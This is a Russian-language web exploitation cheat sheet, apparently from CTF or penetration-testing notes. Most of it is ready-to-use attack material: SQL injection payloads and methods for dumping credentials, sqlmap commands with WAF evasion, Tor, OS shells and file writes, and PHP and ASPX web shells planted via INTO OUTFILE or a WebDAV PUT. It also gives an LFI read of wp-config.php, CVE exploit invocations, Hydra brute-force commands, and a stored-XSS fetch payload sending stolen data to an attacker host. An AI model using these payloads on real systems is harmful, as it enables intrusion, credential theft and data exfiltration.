# 2. Web Exploitation

## SQL Injection

### Детекция (первый шаг — всегда)
Подать по очереди, сравнивая с baseline-ответом (обычным `id=1`):
```sql
'                -- сломать синтаксис — ошибка подтверждает инъекцию
''               -- экранированная кавычка — если ошибки нет, значит сами
                 -- кавычки уже где-то "гасятся", ищите другой контекст
'-- -            -- закомментировать остаток запроса (MySQL/MSSQL)
' OR '1'='1      -- always-true
' AND '1'='2     -- always-false (сверить, отличается ли ответ от '1'='1')
```
Если ошибка СУБД видна в ответе — это error-based (см. ниже). Если ответ
просто отличается (другой текст/код/объём данных) без видимой ошибки —
boolean-based blind. Если ответ идентичен в обоих случаях — проверять
time-based (`SLEEP`/`WAITFOR`).

### Базовый auth bypass
```sql
' OR 1=1--
'||1;#
admin'-- -
admin'#
' OR 1=1-- -
') OR ('1'='1
' OR 1=1 LIMIT 1-- -
```
Все формы решают одну задачу — сделать условие `WHERE` всегда истинным и
закомментировать остаток запроса; конкретный синтаксис (`--`, `#`, `/*`)
зависит от СУБД (MySQL принимает `#` и `-- ` с пробелом, MSSQL/Oracle —
только `--`). `LIMIT 1` полезен, когда бэкенд ожидает ровно одну строку
результата (иначе может упасть с другой ошибкой вместо успешного логина).

UNION-based извлечение схемы/данных (пример из практики, 10 колонок):
```
search=1337'union+select+1,2,3,(select+group_concat(table_name)+from+information_schema.tables+where+table_schema='<db>'),5,6,7,8,9,10--+-
search=1337'union+select+1,2,3,(select+*+from+<table>),5,6,7,8,9,10--+-
```

## Методология UNION-based SQLi (правильный порядок)

Важно идти именно в такой последовательности — каждый шаг даёт данные,
необходимые для следующего:

1. **Подтвердить инъекцию.** Подать `'`, `"`, `')`  и т.п. → смотреть на
   ошибку СУБД или изменение поведения страницы по сравнению с `baseline`
   (например, `1` и `1'` дают разный результат).
   ```
   search=test'
   ```
2. **Определить число колонок в исходном запросе** — ОБЯЗАТЕЛЬНО до
   `UNION SELECT`, иначе он просто не выполнится (ошибка
   "different number of columns").
   ```
   search=test' ORDER BY 1--
   search=test' ORDER BY 2--
   ... (увеличивать, пока не словите ошибку — N-1 и есть число колонок)
   ```
   либо через сам UNION с NULL (NULL проходит под любой тип данных):
   ```
   search=test' UNION SELECT NULL,NULL,NULL--
   ```
3. **Найти, какие колонки отображаются на странице** — подставить в
   каждую позицию уникальную метку и посмотреть, где она появится в
   ответе:
   ```
   search=test' UNION SELECT 1,2,3,4,5,6,7,8,9,10--
   ```
   Отображаемые колонки — единственные, куда имеет смысл подставлять
   дальнейшие подзапросы.
4. **Определить СУБД и её версию** (синтаксис и системные таблицы в
   следующих шагах у всех разные!):
   ```sql
   -- MySQL/MariaDB
   UNION SELECT @@version,2,3,...--
   -- MSSQL
   UNION SELECT @@version,2,3,...--
   -- PostgreSQL
   UNION SELECT version(),2,3,...--
   -- Oracle
   UNION SELECT banner,2,3,... FROM v$version--
   ```
   Заодно полезно сразу вытащить текущую БД/юзера — пригодится на шаге 5:
   ```sql
   UNION SELECT database(),user(),3,...--      -- MySQL
   UNION SELECT current_database(),current_user,3,...--  -- PostgreSQL
   ```
5. **Перечислить таблицы доступной схемы/БД** (на MySQL/MSSQL/PostgreSQL —
   через `information_schema`, в Oracle — через `all_tables`):
   ```sql
   search=1337'union+select+1,2,3,(select+group_concat(table_name)+from+information_schema.tables+where+table_schema='<db>'),5,6,7,8,9,10--+-
   ```
6. **Перечислить колонки нужной таблицы** (`information_schema.columns`,
   фильтр по `table_name`):
   ```sql
   SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='<table>'
   ```
7. **Извлечь данные** из найденной таблицы/колонок (на этом шаге
   большинство реальных заданий и заканчиваются):
   ```sql
   search=1337'union+select+1,2,3,(select+*+from+<table>),5,6,7,8,9,10--+-
   ```
   Если нужных колонок несколько, а отображаемая колонка одна —
   склеивать через `concat(col1,0x3a,col2,...)` (MySQL) или `||` (Oracle/
   PostgreSQL), чтобы вывести несколько значений в одном поле.

Коротко: **подтвердить инъекцию → число колонок → отображаемые колонки →
тип/версия СУБД → имя БД → таблицы → колонки → данные.** Пропуск шага 2
или 4 — самая частая причина, почему "рабочий" пейлоад из интернета не
срабатывает на конкретной цели.

Полный справочник синтаксиса под разные СУБД:
[PortSwigger SQL Injection Cheat Sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)

## Методология Error-based SQLi (MySQL — extractvalue/updatexml, правильный порядок)

Колонки считать не нужно (данные идут через текст ошибки, а не через
структуру ответа), но порядок извлечения — тот же принцип, что в UNION:
сначала СУБД/контекст, потом имя БД, потом таблицы, потом колонки, потом
данные. Лимит ~32 символа полезной нагрузки на одно срабатывание — отсюда
`LIMIT`/`SUBSTRING` на последних шагах.

1. **Подтвердить, что ошибка СУБД попадает в ответ и управляема** —
   подать заведомо кривое выражение и убедиться, что текст ошибки виден
   на странице:
   ```sql
   ' AND extractvalue(1,concat(0x7e,'test'))-- -
   ```
   Если в ответе видно `test` внутри текста ошибки XPATH — канал рабочий.
2. **Версия/контекст СУБД** (подтверждает, что это именно MySQL/MariaDB —
   `extractvalue`/`updatexml` специфичны для них):
   ```sql
   ' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -
   ```
3. **Имя текущей БД**:
   ```sql
   ' AND extractvalue(1,concat(0x7e,(SELECT database())))-- -
   ```
4. **Таблицы этой БД**:
   ```sql
   ' AND extractvalue(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())))-- -
   ```
5. **Колонки нужной таблицы**:
   ```sql
   ' AND extractvalue(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users')))-- -
   ```
6. **Данные** — если строка не влезает целиком в один вывод ошибки,
   листать `LIMIT 0,1`, `LIMIT 1,1` и т.д.:
   ```sql
   ' AND extractvalue(1,concat(0x7e,(SELECT concat(username,0x3a,password) FROM users LIMIT 0,1)))-- -
   ```

`0x7e` (`~`) — разделитель, чтобы видеть, где в тексте ошибки
(`XPATH syntax error: '~5.7.33...'`) начинаются полезные данные.
`updatexml(1,concat(0x7e,(...)),1)` — эквивалент `extractvalue` другой
функцией, на случай если `extractvalue` отдельно зафильтрован WAF'ом.

## Методология Blind SQLi (Boolean / Time-based, правильный порядок)

Та же последовательность «СУБД → БД → таблицы → колонки → данные», что и
в UNION/error-based, только каждый факт узнаётся не напрямую, а через
true/false (или delay/no-delay) по одному символу за раз — отсюда
принципиально другая механика шагов:

1. **Подтвердить сам канал true/false** — сравнить заведомо true и
   заведомо false условие на идентичном в остальном запросе:
   ```sql
   ' AND 1=1-- -      -- true (должно совпасть с обычным baseline-ответом)
   ' AND 1=2-- -      -- false (ответ должен заметно отличаться)
   ```
   Для time-based — тот же принцип, только сравниваем не текст, а время
   ответа:
   ```sql
   -- MySQL
   ' AND SLEEP(5)-- -
   -- MSSQL
   '; WAITFOR DELAY '0:0:5'-- -
   -- PostgreSQL
   '; SELECT pg_sleep(5)-- -
   -- Oracle
   ' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -
   -- SQLite
   ' AND randomblob(500000000/1)-- -
   ```
2. **Длина строки-ответа** (нужна, чтобы знать, сколько символов
   перебирать на следующем шаге):
   ```sql
   ' AND LENGTH(database())=8-- -
   ' AND LENGTH((SELECT table_name FROM information_schema.tables LIMIT 0,1))>5-- -
   ```
3. **Побайтовый перебор имени БД** (символ за символом, позиция за
   позицией — `ASCII`/`SUBSTRING` для boolean, `IF(...,SLEEP(5),0)` для
   time-based):
   ```sql
   ' AND SUBSTRING(database(),1,1)='a'-- -
   ' AND ASCII(SUBSTRING(database(),1,1))=109-- -
   ' AND IF(SUBSTRING(database(),1,1)='m',SLEEP(5),0)-- -
   ```
4. **Таблицы/колонки** — тот же побайтовый перебор, но источник —
   `information_schema.tables`/`.columns` вместо `database()`:
   ```sql
   ' AND SUBSTRING((SELECT table_name FROM information_schema.tables LIMIT 0,1),1,1)='u'-- -
   ```
5. **Данные** — финальный побайтовый перебор нужного поля:
   ```sql
   ' AND (SELECT COUNT(*) FROM users WHERE username='admin')=1-- -
   ' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='5'-- -
   ```

Делать это вручную дальше первого подтверждения — не имеет смысла
(перебор каждого символа — это ~2-7 запросов на символ в зависимости от
метода): как только канал true/false подтверждён шагом 1, запрос
передаётся в `sqlmap` (`--technique=B` для boolean, `--technique=T` для
time-based) для автоматизации шагов 2-5.

## sqlmap — справочник

### Базовый запуск
```bash
# GET-параметр (звёздочка не нужна, если параметров в URL несколько — sqlmap
# тестирует все; чтобы указать явно — p=<name>)
sqlmap -u "http://target.com/page.php?id=1"

# Полный фарм по уже найденной уязвимости: все БД, дамп всего, в 10 потоков
sqlmap -u "http://target/?id=1" --batch --dbs --dump-all --threads=10

# POST-форма логина
sqlmap -u "http://target/login" --data="u=admin&p=x" --level=3 --risk=2 --dbs

# Из файла запроса (Burp/ZAP, Save item / Copy to file)
sqlmap -r request.txt

# Через прокси (например, Burp, чтобы видеть трафик живьём)
sqlmap -u "http://target.com/?id=1" --proxy="http://127.0.0.1:8080"
```
`--batch` — не задавать вопросов, использовать ответы по умолчанию (нужно
почти всегда при автоматизации/скриптах). `--level`/`--risk` (1-5/1-3) —
сколько точек инъекции и сколько потенциально опасных пейлоадов пробовать;
дефолт (1/1) часто пропускает инъекции в заголовках/cookie и более редкие
техники — поднимать до 3-5/2-3, если дефолт ничего не нашёл.

### Точка инъекции — заголовки / cookie / звёздочка
```bash
# Инъекция в произвольном заголовке
sqlmap -u "http://target/" --headers="X-Forwarded-For: *"

# Инъекция в cookie
sqlmap -u "http://target/" --cookie="PHPSESSID=abc123"
sqlmap -u "http://target/" --headers="X-Forwarded-For: 127.0.0.1"

# Звёздочка (*) — явно указать позицию инъекции внутри значения, если
# sqlmap сам не находит нужный параметр
sqlmap -u "http://target/" --cookie="id=1*" --dbs
```

### Enumeration (после подтверждения инъекции)
```bash
sqlmap -u "URL" -f --banner                        # баннер/версия СУБД
sqlmap -u "URL" --current-user --current-db --is-dba
sqlmap -u "URL" --dbs                               # список БД
sqlmap -u "URL" -D dbname --tables                  # таблицы в БД
sqlmap -u "URL" -D dbname -T users --columns        # колонки таблицы
sqlmap -u "URL" -D dbname -T users --dump           # дамп всей таблицы
sqlmap -u "URL" -D dbname -T users -C username,password --dump  # конкретные колонки
```

### Техника/скорость
```bash
--technique=B      # форсировать boolean-blind (когда канал уже подтверждён вручную)
--technique=T       # форсировать time-based
--random-agent --delay=1    # случайный User-Agent + задержка между запросами (обход простого rate-limit/WAF)
```

### Обход WAF — tamper-скрипты
```bash
--tamper=space2comment          # пробелы → /**/
--tamper=between                # > и < → BETWEEN
--tamper=randomcase             # СлУчАйНыЙ регистр ключевых слов
--tamper=charencode             # URL-кодирование
--tamper=base64encode           # payload в base64
--tamper=modsecurityversioned   # обход ModSecurity
--tamper=apostrophemask         # ' → %EF%BC%87 (полноширинный апостроф)

sqlmap --tamper=space2comment,charencode,randomcase -u "URL"  # цепочка
sqlmap --list-tampers                                          # полный список
```

### Файлы и RCE через СУБД (нужны соответствующие привилегии на сервере)
```bash
sqlmap -u "URL" --file-read=/etc/passwd
sqlmap -u "URL" --file-write=shell.php --file-dest=/var/www/html/shell.php
sqlmap -u "URL" --os-shell                 # интерактивный shell через SQL (нужны права на запись + известный веб-путь)
sqlmap -u "URL" --os-cmd="whoami"          # разовая команда ОС
sqlmap -u "URL" --sql-query="SELECT @@version"   # произвольный SQL-запрос
```

### Через Tor / сохранение результатов
```bash
sqlmap -u "URL" --tor --tor-type=SOCKS5 --check-tor   # проверка, что трафик реально идёт через Tor
sqlmap -u "URL" --output-dir=./results                # свой каталог вывода (по умолчанию ~/.sqlmap/output/<host>/)
sqlmap -u "URL" -D db -T users --dump --csv           # дамп в CSV
sqlmap -u "URL" --resume                              # продолжить прерванную сессию (по данным в output-dir)
```

## Чтение/запись файлов (MySQL, нужен `FILE` privilege + `secure_file_priv` не ограничен)
```sql
-- Чтение
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL,NULL-- -
' UNION SELECT LOAD_FILE('/var/www/html/config.php'),NULL,NULL-- -

-- Запись веб-шелла (нужен путь, доступный на запись веб-серверу)
' UNION SELECT '<?php system($_GET["cmd"]); ?>',NULL,NULL INTO OUTFILE '/var/www/html/shell.php'-- -
```

## WAF Bypass — быстрый справочник
```sql
-- Комментарии внутри ключевых слов
UN/**/ION SEL/**/ECT
/*!UNION*/ /*!SELECT*/

-- Регистр
uNiOn SeLeCt

-- URL-кодирование
%27 OR %271%27%3D%271
%55NION %53ELECT

-- Замена пробелов
UNION%09SELECT
UNION%0ASELECT
UNION(SELECT

-- Двойное URL-кодирование
%2527  →  %27  →  '
```

## Справочник по СУБД
| СУБД | Версия | Текущая БД | Текущий юзер | Таблицы |
|------|---------|-----------|--------------|--------|
| MySQL | `@@version` | `database()` | `user()` | `information_schema.tables` |
| MSSQL | `@@version` | `db_name()` | `system_user` | `information_schema.tables` |
| PostgreSQL | `version()` | `current_database()` | `current_user` | `information_schema.tables` |
| Oracle | `v$version` | `SELECT ora_database_name FROM dual` | `SELECT user FROM dual` | `all_tables` |
| SQLite | `sqlite_version()` | n/a | n/a | `sqlite_master` |

## Комментарии по СУБД
| СУБД | Строчный | Блочный |
|------|-------------|---------------|
| MySQL | `-- -` или `#` | `/* */` |
| MSSQL | `--` | `/* */` |
| PostgreSQL | `--` | `/* */` |
| Oracle | `--` | `/* */` |
| SQLite | `--` | `/* */` |

## IIS / WebDAV

Сканирование коротких имён файлов (баг `~1` tilde enumeration в старых
IIS) — находит реальные 8.3-имена файлов/папок даже при заблокированном
листинге:
```bash
python3 iis_shortname_scan.py http://<target>/
```

Проверка, разрешён ли метод `PUT` на WebDAV (без аутентификации):
```bash
curl -s -o /dev/null -w "PUT aspx: %{http_code}\n" -X PUT \
  --data '<%@ Page Language=Jscript%><%Response.Write(1+1)%>' \
  http://<target>/webdav/test.aspx
```
`401` — требуется аутентификация для записи (пробовать креды, найденные
ранее — брутфорс/дефолты/конфиги); `201`/`204` — файл уже записан без
аутентификации, можно сразу класть веб-шелл.

Если `401` — повторить `PUT` с NTLM-аутентификацией (креды, например, из
другого сервиса/конфига):
```bash
curl -v --ntlm -u '<user>:<password>' -T cmd.aspx http://<target>/webdav/cmd.aspx
```

ASPX command-exec веб-шелл (минимальный, под `curl -T`/WebDAV):
```aspx
<%@ Page Language="C#" %>
<%
  string cmd = Request.QueryString["cmd"];
  if (!string.IsNullOrEmpty(cmd)) {
    var proc = new System.Diagnostics.Process();
    proc.StartInfo.FileName = "cmd.exe";
    proc.StartInfo.Arguments = "/c " + cmd;
    proc.StartInfo.UseShellExecute = false;
    proc.StartInfo.RedirectStandardOutput = true;
    proc.Start();
    Response.Write("<pre>" + proc.StandardOutput.ReadToEnd() + "</pre>");
  }
%>
```
Использование: `http://<target>/webdav/cmd.aspx?cmd=whoami`.

Частые источники утечки информации на IIS:
```bash
curl http://<target>/web.config        # иногда отдаётся напрямую — там
                                        # могут быть строки подключения/креды
curl http://<target>/trace.axd         # ASP.NET trace viewer — если включён,
                                        # палит пути, сессии, иногда креды в
                                        # заголовках прошлых запросов
```

## File Upload → RCE
Типичный обход фильтра расширений (перехват запроса в Burp и переименование
payload'а):
```
shell.php  →  shell.phar / shell.php.jpg / shell.jpg.phar  (в зависимости от того,
                как сервер определяет тип файла)
```
Воркфлоу: перехватить запрос загрузки в Burp Suite → подменить
имя/контент-тайп → отправить → запустить листенер → обратиться к
загруженному файлу напрямую по URL.
```bash
nc -lnvp 9001
```

## LFI через уязвимые плагины (пример — WordPress mail-masta)
Параметр, передающий путь в `include`/функцию чтения файла без
санитизации — пробовать php-обёртки, чтобы прочитать исходник (а не
исполнение) PHP-файлов, включая конфиги с паролем к БД:
```
http://<target>/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=php://filter/convert.base64-encode/resource=/var/www/html/wordpress/wp-config.php
```
Ответ придёт в base64 — декодировать (`base64 -d`), внутри — `DB_NAME`,
`DB_USER`, `DB_PASSWORD` и т.п. из `wp-config.php`.

## Известные CVE, которые встречались
- **Pluck CMS 4.7.13** — authenticated file upload RCE (CVE-2020-29607).
  PoC: `github.com/estebanzarate/CVE-2020-29607-...` или
  `github.com/Hacker5preme/Exploits/tree/main/CVE-2020-29607-Exploit`
  ```bash
  python3 exploit.py <target> 80 <password> /app/pluck-4.7.13
  ```
- **osCommerce 2.3.4** — публичный RCE-эксплойт (искать по версии на
  exploit-db).
- **Umbraco CMS** — authenticated RCE через backoffice:
  `github.com/noraj/Umbraco-RCE`
- **WordPress** — брут логина (`wpscan`/`hydra`), уязвимая тема/плагин
  (например уязвимый `archive.php` в кастомной теме — читать исходники
  темы на предмет `include`/`eval` по пользовательскому вводу).

## Auth bypass / логика на клиенте
Если при вводе неверных кредов запрос на сервер не уходит — проверка идёт
на клиенте (JS). Смотреть исходный код / DevTools — креды либо захардкожены,
либо сравнение видно в коде.

## Brute force веб-форм (Hydra)
```bash
hydra -L <userlist> -p <single_pass> <target> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PWD^:Invalid username" -t 10

hydra -l <user> -P <wordlist> <target> http-post-form \
  "/wp-login.php:log=^USER^&pwd=^PWD^:<failure_string>" -t 30
```
`<failure_string>` — уникальная подстрока, которая встречается в ответе
ТОЛЬКО при неудачном логине (отличать от успешного редиректа).

Пример с другим приложением (SquirrelMail) — показывает, что синтаксис
`http-post-form` одинаков для любой формы логина, меняются только путь,
имена полей и строка неудачи:
```bash
hydra -l <user> -P <wordlist> <target> http-post-form \
  "/squirrelmail/src/login.php:login_username=^USER^&secretkey=^PWD^&js_autodetect_results=1&just_logged_in=1:Unknown user or password incorrect." -F -t 10
```
`-F` — остановить атаку после первого найденного валидного пароля.

## XSS — эксфильтрация данных через fetch
Если найден **stored XSS** (payload сохраняется и выполняется у другого
пользователя/админа при просмотре страницы), классический способ вытащить
данные — заставить браузер жертвы прочитать интересующий файл/эндпоинт и
отправить содержимое на свой сервер:
```html
<script>fetch("http://127.0.0.1/dir/pass.txt").then(r=>r.text()).then(t=>fetch("http://<attacker-ip>:5555?q="+btoa(t),{mode:"no-cors"}))</script>
```
Разбор:
- Первый `fetch` идёт **от имени браузера жертвы** (используются её
  cookies/сессия) к пути, который сам по себе может быть недоступен
  снаружи (`127.0.0.1` — т.е. цель читает файл со своего же сервера).
- `btoa(t)` — base64, чтобы не ломать URL спецсимволами.
- Второй `fetch` на свой listener (`nc -lnvp 5555` или простой HTTP-сервер)
  с `mode: "no-cors"` — чтобы браузер не блокировал кросс-доменный запрос
  (ответ не читается, важна только сама отправка данных через query string).
- Условие эксплуатации: XSS должен быть **stored** (или reflected, доставленный
  жертве, например, через ссылку/CSRF), и сама жертва должна иметь доступ к
  запрашиваемому ресурсу (сессия/IP-based access), которого у атакующего
  напрямую нет.

## JWT / токены
Если приложение использует JWT — проверять `alg: none`, слабый секрет
(brute force через `jwt_tool`/`hashcat -m 16500`), подмену payload'а
(например, роли `admin: false → true`) и пересборку токена вручную.
